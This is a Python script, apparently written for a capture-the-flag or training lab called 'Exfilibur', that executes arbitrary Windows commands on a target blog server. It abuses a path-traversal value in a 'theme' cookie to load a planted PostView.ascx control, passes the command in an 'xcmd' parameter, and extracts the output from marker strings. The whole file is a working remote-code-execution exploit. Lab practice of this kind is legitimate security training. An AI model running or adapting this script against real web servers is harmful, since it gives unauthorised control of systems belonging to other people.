#!/usr/bin/env python3
"""Execute a command through the PostView.ascx control in the Exfilibur lab."""

import argparse
from html import unescape
import re
import sys

import requests


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("target", help="Lab Machine IP")
    parser.add_argument("command", help="Windows command to run on the lab")
    args = parser.parse_args()

    response = requests.get(
        f"http://{args.target}/blog/",
        params={"xcmd": args.command},
        cookies={"theme": "../../App_Data/files/"},
        timeout=40,
    )
    match = re.search(
        r"EXFILIBUR_START\s*(.*?)\s*EXFILIBUR_END",
        response.text,
        flags=re.DOTALL,
    )
    if not match:
        print(f"No command output marker (HTTP {response.status_code})", file=sys.stderr)
        return 1
    print(unescape(match.group(1)).strip())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
